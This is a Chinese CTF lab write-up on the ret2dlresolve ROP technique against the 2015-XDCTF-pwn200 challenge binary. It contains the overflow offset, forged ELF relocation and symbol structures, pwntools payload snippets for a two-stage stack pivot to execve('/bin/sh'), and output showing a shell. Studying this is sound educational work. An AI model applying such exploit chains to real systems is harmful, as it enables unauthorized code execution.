# 高级 ROP：ret2dlresolve（2015-XDCTF-pwn200）

> 本文直接使用 ctf-wiki 高级 ROP · ret2dlresolve 一节的 **2015-XDCTF-pwn200 原题**（32 位 partial-relro 版本），配合同版本 glibc 2.23 的 loader + libc，按 wiki 的“原理 → 示例 → 思考”顺序复现。仓库里之前基于 `ret/ret2libc3` 的版本已经替换。
>
> 靶场目录：[ret/xdctf-pwn200](../ret/xdctf-pwn200)（`main_partial_relro_32`、`main.c`、`libc.so.6`、`ld-2.23.so`、`run.sh`）
> 脚本：[src/exp_rop/ret2dlresolve.py](../src/exp_rop/ret2dlresolve.py)
> 文中地址与运行输出均为本机实测。

## 一、原理

### 1.1 动态链接器是怎么找到函数的

程序第一次调用某个 libc 函数时，PLT 里保存的还是一个“未解析”的地址。以 `read` 为例，调用过程大致是：

```text
call read@plt
  └─ jmp *GOT[read]            ; 未解析时指向 plt 的下一条指令
     push reloc_index          ; read 在 .rel.plt 里的偏移
     jmp plt0
       ├─ push GOT[1]          ; link_map
       └─ jmp GOT[2]           ; _dl_runtime_resolve(link_map, reloc_index)
            └─ _dl_fixup(link_map, reloc_index)
                 reloc = .rel.plt + reloc_index
                 sym   = .dynsym + (reloc->r_info >> 8) * 16
                 name  = .dynstr + sym->st_name
                 在 libc 里按 name 查符号
                 把结果写到 reloc->r_offset
                 跳到解析出的地址
```

pwn200 的 `plt0` 就是这条路径的入口：

```asm
08048370 <.plt>:
 8048370:  push   0x804a004          ; GOT[1] = link_map
 8048376:  jmp    *0x804a008         ; GOT[2] = _dl_runtime_resolve
```

关键点在于：重定位项、符号、字符串这三样东西的地址，都是通过 `.dynamic` 里的 `DT_JMPREL` / `DT_SYMTAB` / `DT_STRTAB` 加上我们提供的偏移算出来的。**只要能写一块可写内存，就可以伪造它们**，让链接器按我们想要的名字去解析函数。

### 1.2 需要伪造什么

32 位下三个结构分别是：

```c
typedef struct {           /* Elf32_Rel，8 字节 */
    Elf32_Addr r_offset;   /* 解析结果写到哪里 */
    Elf32_Word r_info;     /* (sym_index << 8) | 7 */
} Elf32_Rel;

typedef struct {           /* Elf32_Sym，16 字节 */
    Elf32_Word    st_name; /* 名字相对 .dynstr 的偏移 */
    Elf32_Addr    st_value;
    Elf32_Word    st_size;
    unsigned char st_info; /* 0x12 = GLOBAL | FUNC */
    unsigned char st_other;
    Elf32_Half    st_shndx;/* 0 = UND */
} Elf32_Sym;
```

换算公式：

```text
sym_index    = (sym_addr - .dynsym) / 16          # 必须是整数
r_info       = (sym_index << 8) | 7               # 7 = R_386_JMP_SLOT
reloc_index  = rel_addr - .rel.plt                # 32 位是字节偏移，不是下标
st_name      = string_addr - .dynstr
```

于是只要在 `.bss` 里伪造一条 `Elf32_Rel`、一个 `Elf32_Sym` 和一个字符串（这里用 `"execve"`），再把 `reloc_index` 指到假重定位项上，链接器就会把 `execve` 解析出来并直接跳过去。

注意：`_dl_fixup` 还会用 `vernum[sym_index]` 查符号版本。本靶场的假符号下标是 `0x277`，对应槽 `0x80487c6` 读出 `0`，所以按无版本符号解析；换地址或换符号名长度时要重新检查这个槽（见 3.2）。

## 二、示例：以 2015-XDCTF-pwn200 为例

### 2.1 运行环境与保护检查

pwn200 的 `PT_INTERP` 是 `/lib/ld-linux.so.2`。本机是 glibc 2.39，直接运行它也能启动，但那样加载的是系统 libc；为了跟原题的 2.23 一致，本目录用配套的 loader 显式启动：

```bash
# 在仓库根目录：
bash ret/xdctf-pwn200/run.sh

# 或手动进入目录：
cd ret/xdctf-pwn200
./ld-2.23.so --library-path . ./main_partial_relro_32
```

这样不修改原二进制的任何字节。原题目录里还带了一个 `ld-linux.so.2`，这里改用与 `libc.so.6` 同版本的 `ld-2.23.so`，保证 loader 和 libc 严格配套。

检查保护：

```text
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
Stripped:   No
```

Partial RELRO 意味着 `.got.plt` 仍可写、第一次调用还能走懒绑定；没有 canary 可以一路覆盖到返回地址；NX 意味着只能 ROP；非 PIE 意味着地址固定。（截图 18）

### 2.2 寻找程序的漏洞

`main.c` 的内容：

```c
#include <unistd.h>
#include <stdio.h>
#include <string.h>

void vuln()
{
    char buf[100];
    setbuf(stdin, buf);
    read(0, buf, 256);
}

int main()
{
    char buf[100] = "Welcome to XDCTF2015~!\n";

    setbuf(stdout, buf);
    write(1, buf, strlen(buf));
    vuln();
    return 0;
}
```

`vuln` 的反汇编：

```asm
080484f6 <vuln>:
 80484f6:  push   %ebp
 80484f7:  mov    %esp,%ebp
 80484f9:  push   %ebx
 80484fa:  sub    $0x74,%esp
 8048508:  mov    -0x8(%ebx),%eax        ; stdin
 804850e:  mov    (%eax),%eax
 8048513:  lea    -0x6c(%ebp),%edx        ; buf = ebp-0x6c
 8048518:  call   8048380 <setbuf@plt>
 8048523:  push   $0x100                 ; 读 256 字节
 8048528:  lea    -0x6c(%ebp),%eax
 804852e:  call   8048390 <read@plt>
 804853a:  leave
 804853b:  ret
```

缓冲区在 `ebp-0x6c`，保存的 `ebp` 在 `ebp`，返回地址在 `ebp+4`，所以：

```text
buf -> saved ebx -> saved ebp -> 返回地址
0x00              0x68         0x6c        0x70
```

填充到返回地址是 `0x70`（112）字节；`read` 只给 256 字节，一包放不下“伪造结构 + 完整链”，所以需要分两阶段。（截图 19）

简单浏览一下程序可以发现，它既没有 `system`，也没有 `"/bin/sh"`，所以这些都需要我们自己构造。

### 2.3 基本利用思路

基本利用思路如下：

- 第一次溢出只发一条短链：`read(0, BASE, 0x400)`，把第二段链和伪造结构写进 `.bss`，然后用 `leave; ret` 把栈迁移到 `BASE`；
- 第二段链从 `BASE` 开始：`[plt0][reloc_index][fake_ret]["/bin/sh"][0][0]`；
- 链接器按我们伪造的 `Elf32_Rel` / `Elf32_Sym` / `"execve"` 解析出 `execve`，再以 `"/bin/sh"` 为参数执行。

这里需要解释三个“为什么”：

- **为什么要栈迁移**：`read(0, buf, 256)` 只能写 256 字节，而第二段链加上伪造结构超过这个长度；把栈迁到 `.bss` 后，第二段 `read` 可以写 0x400 字节。
- **为什么用 `execve` 而不是 `system`**：`execve` 是 libc 导出符号，链接器按名字就能解析；`execve("/bin/sh", NULL, NULL)` 成功后会直接替换进程，退出干净。
- **为什么可以直接写 `.bss`**：pwn200 的 `.bss` 从 `0x804a028` 开始，只占 4 字节，后面同页都是可写的；选 `BASE = .bss + 0x800 = 0x804a828`，不会碰到 GOT（`0x804a000` 附近）。

### 2.4 编写 exp

先列出伪造需要用到的地址：

| 名称 | 地址 |
| --- | --- |
| `plt0` | `0x8048370` |
| `.rel.plt`（JMPREL） | `0x8048324` |
| `.dynsym` | `0x80481cc` |
| `.dynstr` | `0x804826c` |
| `DT_VERSYM` | `0x80482d8` |
| `read@plt` | `0x8048390` |
| `leave; ret` | `0x8048465` |
| `.bss` | `0x804a028` |
| 伪造结构基址 `BASE` | `0x804a828` |

**第一段：栈迁移**

```text
[0x6c 填充][saved ebp = BASE-4][read@plt][leave;ret][0][BASE][0x400]
```

`read(0, BASE, 0x400)` 返回后跳到 `leave; ret`：`leave` 把 `esp` 设为 `BASE-4`，弹出 `ebp` 后 `esp = BASE`，`ret` 就从 `BASE` 处取下一段链。

**第二段：伪造 + 调用**

```text
BASE+0x000  [plt0]
BASE+0x004  [reloc_index = 0x2628]
BASE+0x008  [0xdeadbeef]          execve 的“返回地址”
BASE+0x00c  ["/bin/sh" 地址]
BASE+0x010  0                     argv
BASE+0x014  0                     envp
BASE+0x100  "execve\0"
BASE+0x114  Elf32_Sym
BASE+0x124  Elf32_Rel
BASE+0x200  r_offset（解析结果写这里）
BASE+0x300  "/bin/sh\0"
```

实际计算：

```text
BASE       = 0x804a828
name       = 0x804a928   (BASE + 0x100)
sym        = 0x804a93c   (相对 .dynsym 对齐到 16)
sym_index  = 0x277
rel        = 0x804a94c
reloc_index= 0x2628
st_name    = 0x26bc
r_info     = 0x27707
r_offset   = 0x804aa28   (BASE + 0x200)
binsh      = 0x804ab28   (BASE + 0x300)
versym槽   = 0x80487c6 = 0
```

脚本里按机器码/ELF 信息自动算这些值，并在写 payload 前检查 versym 槽：

```python
sym_addr = align_relative(name_addr + len(name), dynsym, 16)
sym_index = (sym_addr - dynsym) // 16
reloc_index = (sym_addr + 16) - jmprel
r_info = (sym_index << 8) | 7
```

第一段和第二段的发送：

```python
stage1 = flat(
    b"a" * 0x6c,
    base - 4,
    read_plt, LEAVE_RET,
    0, base, 0x400,
)
p.send(stage1)
time.sleep(0.5)
p.send(stage2)
```

### 2.5 运行结果

```text
[*] read@plt=0x8048390 base=0x804a828 bss=0x804a028
[*] plt0=0x8048370 reloc_index=0x2628 sym=0x804a93c index=0x277 versym[0x80487c6]=0
[+] Starting local process '.../ret/xdctf-pwn200/ld-2.23.so': pid 6875
uid=1000(chenzhiwei) gid=1000(chenzhiwei) groups=1000(chenzhiwei),4(adm),24(cdrom),...
```

验证时把 `p.interactive()` 换成发送 `id; echo PWN200_OK; exit`，`PWN200_OK` 用于断言确实拿到了 shell，进程退出码为 0。整个过程中没有泄漏任何 libc 地址。（截图 22）

## 三、思考

### 3.1 输入长度与栈迁移

pwn200 的第一次 `read` 只给 256 字节，所以必须先把第二段链写进 `.bss` 再迁移过去。这也是 wiki 32 位手工版 `stage1` 用 `rop.read` + `rop.migrate` 的原因。

如果题目的第一次输入足够大（比如能直接写 0x400 字节），就可以省掉迁移，直接在第一次溢出里把伪造结构放进 `.bss`（之前基于 `ret2libc3` 的版本就是这种写法）。

### 3.2 versym 的坑

`_dl_fixup` 会用 `vernum[sym_index] & 0x7fff` 找符号版本。如果这个值很大，`l_versions[ndx]` 会越界，表现为在 `ld.so` 里按错误下标访问版本结构时崩溃——wiki 32 位 `stage4` 正是崩在这里。

本靶场 `sym_index = 0x277`，`VERSYM + 2 * 0x277 = 0x80487c6`，落在代码页尾的零填充区，读出 `0`，所以安全。换 `BASE` 或符号名长度后必须重新算这个槽；64 位版本里 wiki 还演示了通过泄漏 link_map 把 `l_info[VERSYM]` 置空的做法。

### 3.3 三个 RELRO 变体

wiki 的 pwn200 有 `no-relro`、`partial-relro`、`full-relro` 三个版本：

- `no-relro`：可以改 `.dynamic` 里的 `DT_STRTAB`，伪造字符串表；
- `partial-relro`：本文的版本，`.dynamic` 只读，必须伪造重定位项/符号；
- `full-relro`：`.got.plt` 只读且关闭懒绑定，`plt0` 走不通，这条链失效。

### 3.4 几个小坑

- **cdecl 参数槽**：`read` 返回后参数槽还在栈上；本解法用 `leave; ret` 直接换栈，避开了清理参数的问题。如果改成直接跳 `plt0`，需要先把这些参数槽弹掉。
- **符号对齐**：`sym_addr - .dynsym` 必须是 16 的倍数，且要按 `.dynsym` 的地址做**相对**对齐，不能简单按绝对地址对齐。
- **`reloc_index` 是字节偏移**：32 位是 `Elf32_Rel`（`PLTREL = REL`），`reloc_index = rel_addr - .rel.plt`。
- **loader 与 libc 要配套**：只换 `libc.so.6` 不换 loader 会报 `GLIBC_PRIVATE` 或直接段错误；本目录用同一套 2.23-0ubuntu9 的 loader + libc。

## 四、参考与环境

- CTF Wiki：高级 ROP · ret2dlresolve —— https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/ret2dlresolve/
- 原题：2015-XDCTF-pwn200 —— https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2dlresolve/2015-xdctf-pwn200
- pwntools 文档 —— https://docs.pwntools.com/

复现命令：

```bash
bash ret/xdctf-pwn200/run.sh              # 用 2.23 loader 运行原版 pwn200
.venv/bin/python src/exp_rop/ret2dlresolve.py   # 运行 exploit，进入 shell 后执行 id
```

## 附录：实验截图清单

> 编号接着 `ret2csu` 的 11–17，如果报告里已有别的编号，把文件名整体替换掉即可。

> **【截图 18】原版 pwn200 与保护检查**
>
> 采集命令：`file ret/xdctf-pwn200/main_partial_relro_32`、`.venv/bin/pwn checksec ret/xdctf-pwn200/main_partial_relro_32`、`printf '' | bash ret/xdctf-pwn200/run.sh`
>
> 画面应包含：`ELF 32-bit LSB executable`、`interpreter /lib/ld-linux.so.2`，以及 `Partial RELRO / No canary found / NX enabled / No PIE (0x8048000)`，最后能看到 `Welcome to XDCTF2015~!`。
>
> 待插入：`images/18_ret2dlresolve_checksec.png`

> **【截图 19】main.c 与 vuln 反汇编**
>
> 采集命令：`cat ret/xdctf-pwn200/main.c`、`objdump -d ret/xdctf-pwn200/main_partial_relro_32 --disassemble=vuln`
>
> 画面应包含：`char buf[100]`、`read(0, buf, 256)`，以及 `lea -0x6c(%ebp)`、`push $0x100`、`call read@plt`、`leave`、`ret`。
>
> 待插入：`images/19_ret2dlresolve_vuln.png`

> **【截图 20】动态链接结构**
>
> 采集命令：`readelf -SW ret/xdctf-pwn200/main_partial_relro_32 | grep -E '\.plt|\.rel.plt|\.dynsym|\.dynstr|\.gnu.version|\.bss'`、`readelf -dW ret/xdctf-pwn200/main_partial_relro_32 | grep -E 'JMPREL|SYMTAB|STRTAB|VERSYM'`、`objdump -d ret/xdctf-pwn200/main_partial_relro_32 --section=.plt | head -8`
>
> 画面应包含：`plt0=0x8048370`、`.rel.plt=0x8048324`、`.dynsym=0x80481cc`、`.dynstr=0x804826c`、`VERSYM=0x80482d8`，以及 `push 0x804a004 / jmp *0x804a008`。
>
> 待插入：`images/20_ret2dlresolve_structs.png`

> **【截图 21】伪造结构与两阶段链**
>
> 采集命令：`.venv/bin/python src/exp_rop/ret2dlresolve.py`
>
> 画面应包含：`read@plt=0x8048390 base=0x804a828`，以及 `plt0=0x8048370 reloc_index=0x2628 sym=0x804a93c index=0x277 versym[0x80487c6]=0`。
>
> 待插入：`images/21_ret2dlresolve_layout.png`

> **【截图 22】拿到 shell**
>
> 采集命令：`.venv/bin/python src/exp_rop/ret2dlresolve.py`，进入交互后执行 `id`
>
> 画面应包含：两阶段的日志（`base`、`reloc_index`、`versym`），以及 `uid=1000(...)` 的回显。
>
> 待插入：`images/22_ret2dlresolve_shell.png`
